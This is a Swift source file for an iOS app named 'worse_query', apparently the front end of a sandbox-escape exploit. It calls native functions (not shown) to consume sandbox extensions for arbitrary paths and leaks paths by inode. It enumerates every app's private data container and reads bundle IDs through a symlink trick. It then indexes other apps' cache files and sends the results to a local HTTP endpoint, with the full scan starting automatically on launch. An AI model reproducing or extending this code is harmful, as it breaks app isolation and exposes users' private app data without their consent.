//
//  ContentView.swift
//  worse_query
//
//  Created by Taj C on 8/20/26.
//

import SwiftUI

struct ContentView: View {
    @StateObject private var console = Console()
    @State private var sandboxHandle: Int64?
    @State private var path = "/private/var/mobile/Containers/Shared/AppGroup/"
    
    var body: some View {
        NavigationStack {
            Form {
                Section("Target Path") {
                    TextField("Target", text: $path)
                }
                .disabled(sandboxHandle ?? -255 > 0)
                .disableAutocorrection(true)
                .textInputAutocapitalization(.never)
                
                Section("Escape") {
                    Button("Consume Sandbox Extension") {
                        sandboxHandle = consumeExtension(path)
                    }
                    .disabled(path.isEmpty)
                    .disabled(sandboxHandle ?? -255 > 0)
                    
                    Button("Release Sandbox Extension") {
                        releaseExtension(sandboxHandle ?? -255)
                        sandboxHandle = -255
                    }
                    .disabled(sandboxHandle ?? -255 < 0)
                }
                
                Section("Ad Index") {
                    Button("Index All Apps (by mtime)") { indexApps() }
                }

                Section("Utilities") {
                    ShareLink(item: URL(fileURLWithPath: path)) {
                        Text("Share Contents")
                    }
                }
                .disabled(path.isEmpty)
                
                Section("Enumeration") {
                    // Reliable, but insanely slow
                    Button("Get Paths (pathleak)") {
                        leakPaths(path)
                    }
                    // Only works on directories that can get a parent directory extension (AppGroup and System on 27.x)
                    Button("Get Paths (parentdir)") {
                        listPaths(path)
                    }
                 }
                .disabled(path.isEmpty)
                
                Section("Log") {
                    ScrollViewReader { proxy in
                        ScrollView {
                            Text(console.output)
                                .font(.system(.footnote, design: .monospaced))
                                .textSelection(.enabled)
                                .fixedSize(horizontal: false, vertical: true)
                                .frame(maxWidth: .infinity, alignment: .leading)
                                .id("bottom")
                        }
                        .frame(height: 240)
                        .onChange(of: console.output) { _, _ in
                            withAnimation {
                                proxy.scrollTo("bottom", anchor: .bottom)
                            }
                        }
                    }
                    Button("Clear") {
                        console.output = ""
                        print("hello (again)")
                    }
                }
            }
            .navigationTitle("worse_query")
            .navigationBarTitleDisplayMode(.inline)
            .onAppear() {
                console.start()
                DispatchQueue.main.asyncAfter(deadline: .now() + 0.3) { probeAll() }
            }
        }
    }
    
    func leakPaths(_ filter: String) {
        let files = FileManager.default
        let baselineURL = files.temporaryDirectory.appendingPathComponent(".baseline_\(UUID().uuidString)")
        var baselineInode: UInt64 = 0
        do {
            try "helloworld".write(to: baselineURL, atomically: true, encoding: .utf8)
            var baselineInfo = stat()
            let baselinePath = baselineURL.path
            
            if stat(baselinePath, &baselineInfo) == 0 {
                baselineInode = baselineInfo.st_ino
                print("baseline: \(baselineInode)")
            } else {
                print("Failed to get baseline inode!")
            }
            
            try files.removeItem(at: baselineURL)
        } catch {
            print("Failed to get baseline inode: \(error)")
            return
        }
        
        print("This is gonna take a while...")
        DispatchQueue.main.asyncAfter(deadline: .now() + 0.1) {
            let paths = pathleak(filter, baselineInode) ?? []
            print(paths.count)
            for path in paths {
                let handle = consumeExtension(path)
                if handle > 0 {
                    var buf = [CChar](repeating: 0, count: 512)
                    let len = getxattr(path, "com.apple.containermanager.identifier", &buf, 511, 0, 0)
                    if len > 0 {
                        let bundleID = String(cString: buf)
                        print()
                        print(bundleID + ": " + path)
                        print()
                    }
                    releaseExtension(handle)
                }
            }
            print("Done!")
        }
    }
    
    func listPaths(_ path: String) {
        let handle = consumeExtension(path)
        if handle < 0 {
            print("Failed to get parent directory extension!")
            return
        }
        
        let files = FileManager.default
        let root = URL(filePath: path)
        
        var collected: [String] = []
        
        do {
            let enumerated = try files.contentsOfDirectory(at: root, includingPropertiesForKeys: [.isDirectoryKey], options: [.skipsHiddenFiles])
            
            for fileURL in enumerated {
                let resourceValues = try fileURL.resourceValues(forKeys: [.isDirectoryKey])
                if resourceValues.isDirectory == true {
                    collected.append(fileURL.path)
                }
            }
        } catch {
            print("Failed to load enumerate directories!")
        }
        
        for path in collected {
            print(path)
            var buf = [CChar](repeating: 0, count: 512)
            let len = getxattr(path, "com.apple.containermanager.identifier", &buf, 511, 0, 0)
            if len > 0 {
                let bundleID = String(cString: buf)
                print()
                print(bundleID + ": " + path)
                print()
            }
        }
        
        releaseExtension(handle)
    }
    
    func log(_ t: String) { console.output += t + "\n" }

    func groupID() -> String {
        if let c = wq_auto_group() { return String(cString: c) }
        return "group.cc.forcequit.worse-query"
    }

    func send(_ obj: [String: Any]) {
        guard let data = try? JSONSerialization.data(withJSONObject: obj) else { return }
        var req = URLRequest(url: URL(string: "http://127.0.0.1:8765/index")!)
        req.httpMethod = "POST"
        req.httpBody = data
        req.timeoutInterval = 6
        URLSession.shared.dataTask(with: req) { _, resp, err in
            DispatchQueue.main.async {
                let code = (resp as? HTTPURLResponse)?.statusCode ?? -1
                self.log(err == nil ? "POST ok \(code)" : "POST failed: \(err!.localizedDescription)")
            }
        }.resume()
    }

    func errText() -> String {
        guard let p = wq_last_error() else { return "" }
        return String(cString: p)
    }

    func probeAll() {
        DispatchQueue.global(qos: .utility).async { self.scanAll() }
    }

    func scanAll() {
        autoreleasepool {
        let g = groupID()
        self.log("group: \(g)")
        let fm = FileManager.default
        guard let groupRoot = fm.containerURL(forSecurityApplicationGroupIdentifier: g) else {
            self.log("no group root"); return
        }
        let linkPath = groupRoot.appendingPathComponent("Library/Caches").path
        try? fm.createDirectory(atPath: (linkPath as NSString).deletingLastPathComponent,
                                withIntermediateDirectories: true, attributes: nil)
        let base = "/private/var/mobile/Containers/Data/Application"
        let paths = (pathleak(base, 300000) as? [String]) ?? []
        self.log("containers: \(paths.count)")
        var rows: [[String: Any]] = []
        var batch: [[String: Any]] = []
        var okConsume = 0, failConsume = 0, noBid = 0
        var errSamples: [String] = []
        for (i, p) in paths.enumerated() {
            autoreleasepool {
            let h = worse_query_ex(p, g, false, false, true)
            if h <= 0 { failConsume += 1; return }
            okConsume += 1
            // 重建 symlink：Caches -> 目标容器
            try? fm.removeItem(atPath: linkPath)
            try? fm.createSymbolicLink(atPath: linkPath, withDestinationPath: p)

            if i < 3 {
                let exLink = fm.fileExists(atPath: linkPath)
                let lsLink = (try? fm.contentsOfDirectory(atPath: linkPath))?.count ?? -1
                let exDirect = fm.fileExists(atPath: p)
                let lsDirect = (try? fm.contentsOfDirectory(atPath: p))?.count ?? -1
                self.log("diag link ex=\(exLink) ls=\(lsLink) | direct ex=\(exDirect) ls=\(lsDirect)")
            }
            var bid = ""
            let meta = linkPath + "/.com.apple.mobile_container_manager.metadata.plist"
            if let md = NSDictionary(contentsOfFile: meta) as? [String: Any] {
                bid = (md["MCMMetadataIdentifier"] as? String) ?? ""
            }
            if bid.isEmpty {
                noBid += 1
                if errSamples.count < 6 {
                    let ex = fm.fileExists(atPath: meta)
                    let ls = (try? fm.contentsOfDirectory(atPath: linkPath))?.count ?? -1
                    errSamples.append("nobid ex=\(ex) ls=\(ls) \(p.suffix(10))")
                }
            }
            var newest: Double = 0; var size: Int64 = 0; var newestPath = ""
            if let en = fm.enumerator(atPath: linkPath + "/Library/Caches") {
                var n = 0
                for case let rel as String in en {
                    n += 1; if n > 800 { break }
                    let fp = linkPath + "/Library/Caches/" + rel
                    guard let a = try? fm.attributesOfItem(atPath: fp) else { continue }
                    if let sz = a[.size] as? NSNumber { size += sz.int64Value }
                    if let mt = a[.modificationDate] as? Date, mt.timeIntervalSince1970 > newest {
                        newest = mt.timeIntervalSince1970; newestPath = fp
                    }
                }
            }
            try? fm.removeItem(atPath: linkPath)
            worse_query_release(h)
            if bid.isEmpty { return }
            let row: [String: Any] = ["bid": bid, "mtime": newest, "size": size, "newest": newestPath, "uuid": (p as NSString).lastPathComponent]
            rows.append(row); batch.append(row)
            if batch.count >= 15 {
                let payload = batch; batch = []
                self.send(["stage": "batch", "from": rows.count - payload.count, "total": paths.count, "rows": payload])
            }
            }
            if i % 30 == 0 { Thread.sleep(forTimeInterval: 0.03) }
        }
        if !batch.isEmpty { self.send(["stage": "batch", "from": rows.count - batch.count, "total": paths.count, "rows": batch]) }
        self.log("ok=\(okConsume) fail=\(failConsume) nobid=\(noBid) rows=\(rows.count)")
        // 落盘到自己 Documents，供 house_arrest 拉取
        if let data = try? JSONSerialization.data(withJSONObject: rows, options: [.prettyPrinted]) {
            let out = fm.urls(for: .documentDirectory, in: .userDomainMask)[0].appendingPathComponent("adindex.json")
            try? data.write(to: out)
            self.log("saved \(out.path)")
        }
        self.send(["stage": "done", "total": rows.count, "ok": okConsume, "fail": failConsume, "nobid": noBid, "errors": errSamples, "group": g])
        }
    }

    func indexApps() {
        log("=== start ===")
        let root = "/private/var/mobile/Containers/Data/Application"
        let h = consumeExtension(root)
        guard h > 0 else {
            log("escape failed \(h) \(errText())")
            send(["stage": "escape", "code": h, "detail": errText(), "group": groupID()])
            return
        }
        log("escape ok, handle \(h)")
        let fm = FileManager.default
        guard let dirs = try? fm.contentsOfDirectory(atPath: root) else {
            log("list failed")
            send(["stage": "list", "detail": "contentsOfDirectory failed", "group": groupID()])
            return
        }
        log("dirs: \(dirs.count)")
        var rows: [[String: Any]] = []
        for d in dirs {
            let p = root + "/" + d
            var bid = ""
            let meta = p + "/.com.apple.mobile_container_manager.metadata.plist"
            if let md = NSDictionary(contentsOfFile: meta) as? [String: Any] {
                bid = (md["MCMMetadataIdentifier"] as? String) ?? ""
            }
            var newest: Double = 0; var size: Int64 = 0; var newestPath = ""
            for sub in ["Library/Caches", "tmp"] {
                let base = p + "/" + sub
                guard let en = fm.enumerator(atPath: base) else { continue }
                for case let rel as String in en {
                    let fp = base + "/" + rel
                    guard let a = try? fm.attributesOfItem(atPath: fp) else { continue }
                    if let sz = a[.size] as? NSNumber { size += sz.int64Value }
                    if let mt = a[.modificationDate] as? Date, mt.timeIntervalSince1970 > newest {
                        newest = mt.timeIntervalSince1970; newestPath = fp
                    }
                }
            }
            if !bid.isEmpty {
                rows.append(["bid": bid, "mtime": newest, "size": size, "newest": newestPath, "uuid": d])
            }
        }
        rows.sort { ($0["mtime"] as? Double ?? 0) > ($1["mtime"] as? Double ?? 0) }
        log("indexed \(rows.count) apps")
        send(["stage": "ok", "group": groupID(), "count": rows.count, "rows": rows])
    }

    func consumeExtension(_ path: String) -> Int64 {
        if sandboxHandle ?? -255 > 0 {
            print("already consumed sandbox token!")
            return sandboxHandle ?? -255
        }
        
        var handle: Int64 = -255
        if path.contains("/var/mobile/Containers/Shared/AppGroup") && ProcessInfo.processInfo.operatingSystemVersion.majorVersion == 26 {
            handle = worse_query(path, groupID(), true, false)
        } else {
            handle = worse_query(path, groupID(), false, false)
        }
        switch handle {
        case -1: log("failed to access group!")
        case -2: log("failed to resolve functions!")
        case -3: log("failed to create query!")
        case -4: log("failed to create symlink!")
        case -5: log("query rejected!")
        case -6: log("kernel refused extension issue!")
        case -255: log("target doesn't exist!")
        default: log("handle: \(handle)")
        }
        if handle < 0, let e = wq_last_error(), strlen(e) > 0 {
            log("detail: \(String(cString: e))")
        }
        return handle
    }

    func releaseExtension(_ handle: Int64) {
        if handle < 0 {
            print("sandbox extension hasn't been consumed!")
            return
        }
        worse_query_release(handle)
        print("released sandbox extension!")
    }
}
